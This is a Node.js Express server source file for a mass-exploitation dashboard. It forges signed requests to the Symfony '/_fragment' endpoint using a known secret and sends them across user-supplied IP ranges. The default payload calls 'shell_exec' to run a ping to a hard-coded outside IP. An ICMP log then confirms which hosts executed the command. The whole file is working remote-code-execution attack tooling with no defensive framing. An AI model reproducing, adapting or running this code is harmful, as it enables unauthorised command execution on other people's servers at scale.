require("dotenv").config();
const crypto = require("node:crypto");
const express = require("express");
const fs = require("node:fs");
const path = require("node:path");

const arg = (name, fallback) => {
	const flag = `--${name}`;
	const idx = process.argv.indexOf(flag);
	if (idx !== -1 && process.argv[idx + 1]) return process.argv[idx + 1];
	return fallback;
};

const DEFAULT_SECRET = process.env.SCAN_SECRET;
const DEFAULT_PATH = "_controller=shell_exec&cmd=ping+-c+1+88.210.37.51";
const BASIC_USER = process.env.DASHBOARD_USER;
const BASIC_PASS = process.env.DASHBOARD_PASS;
const PORT = Number(process.env.PORT || arg("port", "3000"));

const ipStorePath = path.join(__dirname, "ips.json");
const icmpLogPath = path.join(__dirname, "icmp_log.jsonl");

const ipToInt = (ip) =>
	ip
		.split(".")
		.map(Number)
		.reduce((acc, octet) => ((acc << 8) + (octet & 0xff)) >>> 0, 0);
const intToIp = (int) =>
	[(int >>> 24) & 0xff, (int >>> 16) & 0xff, (int >>> 8) & 0xff, int & 0xff].join(".");

const loadIps = () => {
	try {
		const raw = fs.readFileSync(ipStorePath, "utf8");
		const parsed = JSON.parse(raw);
		if (Array.isArray(parsed)) return parsed;
		if (parsed && Array.isArray(parsed.ips)) return parsed.ips;
	} catch (_) { }
	return [];
};

const saveIps = (ips) => {
	try {
		fs.writeFileSync(ipStorePath, JSON.stringify(ips, null, 2), "utf8");
	} catch (err) {
		console.error("Failed to save IP store:", err.message);
	}
};

let ipStore = loadIps();

const loadIcmpLog = (limit = 200) => {
	if (!fs.existsSync(icmpLogPath)) return [];
	try {
		const raw = fs.readFileSync(icmpLogPath, "utf8");
		const lines = raw.split(/\r?\n/).filter(Boolean);
		const parsed = lines
			.slice(-limit)
			.map((l) => {
				try {
					return JSON.parse(l);
				} catch (_) {
					return null;
				}
			})
			.filter(Boolean);
		return parsed;
	} catch (err) {
		console.error("Failed to read ICMP log:", err.message);
		return [];
	}
};

const buildData = (controllerPath, extra) => {
	const encodedPath = `_path=${encodeURIComponent(controllerPath)}`;
	return extra ? `/_fragment?${encodedPath}&${extra}` : `/_fragment?${encodedPath}`;
};

const stripOnlyForSignature = (urlStr) =>
	urlStr
		.replace(/([?&])_hash=[^&#]*/i, "$1")
		.replace(/[?&]$/, "");

const sign = (data, key) =>
	crypto.createHmac("sha256", key).update(data, "utf8").digest("base64"); // using raw HMAC -> base64 to match observed hashes

const scanIp = async (ip, controllerPath, extra, secret) => {
	const baseUrl = `http://${ip}`.replace(/\/+$/, "");
	const data = buildData(controllerPath, extra);
	const unsignedUrl = `${baseUrl}${data}`;
	const canonical = stripOnlyForSignature(unsignedUrl);
	const signature = sign(canonical, secret);
	const url = `${unsignedUrl}&_hash=${encodeURIComponent(signature)}`;
	try {
		const res = await fetch(url);
		console.log(res);
		return { ip, status: res.status };
	} catch (err) {
		
	}
};

const scanIps = async (ips, controllerPath, extra, secret, concurrency = 50) => {
	const results = [];
	let idx = 0;
	let inFlight = 0;

	return new Promise((resolve) => {
		const launch = () => {
			if (idx >= ips.length) {
				if (inFlight === 0) resolve(results);
				return;
			}
			const ip = ips[idx++];
			inFlight++;
			scanIp(ip, controllerPath, extra, secret)
				.then((r) => results.push(r))
				.catch((err) => results.push({ ip, error: err.message }))
				.finally(() => {
					inFlight--;
					launch();
				});
		};
		for (let i = 0; i < Math.min(concurrency, ips.length); i++) launch();
	});
};

// Express app
const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());

// Basic auth
app.use((req, res, next) => {
	const header = req.headers.authorization || "";
	const token = header.startsWith("Basic ") ? header.slice(6) : "";
	const decoded = token ? Buffer.from(token, "base64").toString("utf8") : "";
	const [user, pass] = decoded.split(":");
	if (user === BASIC_USER && pass === BASIC_PASS) return next();
	res.set("WWW-Authenticate", 'Basic realm="Dashboard"');
	return res.status(401).send("Auth required");
});

// Static files
app.use(express.static("public"));

// Test endpoint
app.get("/test", (req, res) => {
	res.json({ ok: true, ip: req.ip });
});

// Dashboard redirect
app.get("/", (_req, res) => {
	res.redirect("/dashboard.html");
});

// Scan API
app.post("/scan", async (req, res) => {
	const ips = (req.body.ips || "")
		.split(/\s+/)
		.map((s) => s.trim())
		.filter(Boolean);
	if (!ips.length) return res.status(400).json({ error: "No IPs provided" });

	const controllerPath = req.body.path || DEFAULT_PATH;
	const extra = req.body.extra || "";
	const secret = req.body.secret || DEFAULT_SECRET;
	const concurrency = Math.min(
		Math.max(Number(req.body.concurrency) || 50, 1),
		500
	);

	const results = await scanIps(ips, controllerPath, extra, secret, concurrency);
	res.json({ count: results.length, results });
});

// IP store CRUD
app.get("/ips", (_req, res) => {
	res.json({ ips: ipStore });
});

app.post("/ips", (req, res) => {
	const startIp = (req.body.startIp || "").trim();
	const endIp = (req.body.endIp || "").trim();
	if (!startIp || !endIp) return res.status(400).json({ error: "startIp and endIp required" });
	let start, end;
	try {
		start = ipToInt(startIp);
		end = ipToInt(endIp);
	} catch (err) {
		return res.status(400).json({ error: "Invalid IP format" });
	}
	if (start > end) return res.status(400).json({ error: "startIp must be <= endIp" });
	// protect against huge expansions
	const maxExpand = 50000;
	const count = end - start + 1;
	if (count > maxExpand) return res.status(400).json({ error: `Range too large (>${maxExpand})` });
	const existing = new Set(ipStore);
	let added = 0;
	for (let i = start; i <= end; i++) {
		const ipStr = intToIp(i);
		if (!existing.has(ipStr)) {
			existing.add(ipStr);
			added++;
		}
	}
	if (added === 0) return res.status(200).json({ ips: ipStore, message: "No new IPs added (all duplicates)" });
	ipStore = Array.from(existing);
	saveIps(ipStore);
	res.json({ ips: ipStore, added });
});

app.delete("/ips", (_req, res) => {
	ipStore = [];
	saveIps(ipStore);
	res.json({ ips: ipStore });
});

app.delete("/ips/:ip", (req, res) => {
	const target = (req.params.ip || "").trim();
	if (!target) return res.status(400).json({ error: "ip required" });
	ipStore = ipStore.filter((ip) => ip !== target);
	saveIps(ipStore);
	res.json({ ips: ipStore });
});

// ICMP log (filtered by whitelist)
app.get("/icmp", (req, res) => {
	const limit = Math.min(Math.max(Number(req.query.limit) || 200, 1), 1000);
	const entries = loadIcmpLog(limit);
	const whitelist = new Set(ipStore);
	const filtered = entries.filter((e) => whitelist.has(e.ip));
	res.json({ entries: filtered });
});

app.listen(PORT, () => {
	console.log(`Dashboard listening on http://0.0.0.0:${PORT}`);
});

